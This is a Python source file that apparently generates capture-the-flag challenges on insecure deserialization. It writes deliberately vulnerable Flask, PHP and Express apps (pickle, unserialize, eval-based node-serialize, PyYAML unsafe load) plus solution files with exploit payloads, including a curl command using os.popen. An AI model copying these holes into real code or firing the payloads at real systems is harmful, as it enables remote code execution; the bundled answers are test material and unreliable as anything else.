"""Deserialization emitters (105-108)."""

def register(D, wf, we, wp, sol, RF, RFR, RFL, RFJ, PE, PEJ, df, de, dp,
             BOT, mainb, slug, write):

    # 105 — Python pickle (white-box)
    def emit_105(s):
        app = '''import base64, pickle
from flask import Flask, request, make_response
app=Flask(__name__)

@app.route("/", methods=["GET","POST"])
def home():
    if request.method == "POST":
        sess = request.cookies.get("session","")
        if not sess:
            data = base64.b64encode(pickle.dumps({"user":"guest"})).decode()
            r = make_response("set"); r.set_cookie("session", data); return r
        try:
            obj = pickle.loads(base64.b64decode(sess))  # VULN
            return f"hello {obj}"
        except Exception as e:
            return f"err: {e}", 500
    return "GET / first to set baseline session"

@app.route("/healthz")
def hz(): return "ok"
if __name__=="__main__":
    app.run(host="0.0.0.0", port=80)
'''
        d = wf(s, app)
        body = ("Forge a pickle that reads /flag.txt and embeds it in the response. Replace `session` cookie with base64(pickle(obj))."
                " Use `__reduce__` to spawn `subprocess.check_output(['cat','/flag.txt'])`.")
        write(d / "solution.md", sol(s, body))
    D["105"] = emit_105

    # 106 — PHP unserialize POP chain (white-box)
    def emit_106(s):
        files = {
            "index.php":
            '<?php\n'
            'class FileWriter {\n'
            '  public $path; public $content;\n'
            '  public function __destruct(){ file_put_contents($this->path, $this->content); }\n'
            '}\n'
            '$cookie = $_COOKIE["session"] ?? "";\n'
            'if ($cookie) { @unserialize(base64_decode($cookie)); }\n'
            'if (isset($_GET["dump"])) { echo file_get_contents("/var/www/html/uploads/out.txt"); }\n'
            'echo "session: $cookie";\n',
        }
        d = wp(s, files, extra_dock='RUN mkdir -p /var/www/html/uploads && chown www-data:www-data /var/www/html/uploads\n')
        body = ("Send `session` cookie = base64(serialize(new FileWriter ['path'=>'/var/www/html/uploads/out.txt','content'=>file_get_contents('/flag.txt')])). "
                "Then GET `/?dump=1` to read back.")
        write(d / "solution.md", sol(s, body))
    D["106"] = emit_106

    # 107 — Node.js node-serialize (we emulate with eval-style)
    def emit_107(s):
        app = '''const fs=require("fs"), express=require("express");
const app=express(); app.use(express.json());
const FLAG=fs.readFileSync("/flag.txt","utf8").trim();
function unserialize(s){
  const obj = JSON.parse(s);
  // VULN: walks object and eval's any function-shaped string
  for (const k in obj){
    const v = obj[k];
    if (typeof v === "string" && v.startsWith("_$$ND_FUNC$$_")){
      // eslint-disable-next-line no-eval
      obj[k] = eval("("+v.slice(13)+")")();
    }
  }
  return obj;
}
app.post("/api/profile",(req,res)=>{
  try { res.json(unserialize(JSON.stringify(req.body))); }
  catch(e){ res.status(500).send(String(e)); }
});
app.get("/",(_q,r)=>r.send('POST {"x":"_$$ND_FUNC$$_function(){return require(\\"fs\\").readFileSync(\\"/flag.txt\\",\\"utf8\\")}"}'));
app.get("/healthz",(_q,r)=>r.send("ok"));
app.listen(80,"0.0.0.0");
'''
        d = we(s, app)
        body = "Send the IIFE-shaped payload."
        write(d / "solution.md", sol(s, body))
    D["107"] = emit_107

    # 108 — YAML load (PyYAML)
    def emit_108(s):
        app = '''import yaml
from flask import Flask, request
app=Flask(__name__)

@app.route("/import", methods=["POST"])
def imp():
    body = request.get_data()
    try:
        d = yaml.load(body, Loader=yaml.Loader)  # VULN
        return f"loaded: {d}"
    except Exception as e:
        return f"err: {e}", 500

@app.route("/")
def home(): return "POST YAML with !!python/object/apply tag"
@app.route("/healthz")
def hz(): return "ok"
if __name__=="__main__":
    app.run(host="0.0.0.0", port=80)
'''
        d = wf(s, app, reqs="flask==3.0.3\nPyYAML==6.0.2\n")
        body = ("```\n"
                "curl --data-binary $'!!python/object/apply:os.popen [cat /flag.txt]' http://localhost:8108/import\n"
                "```")
        write(d / "solution.md", sol(s, body))
    D["108"] = emit_108
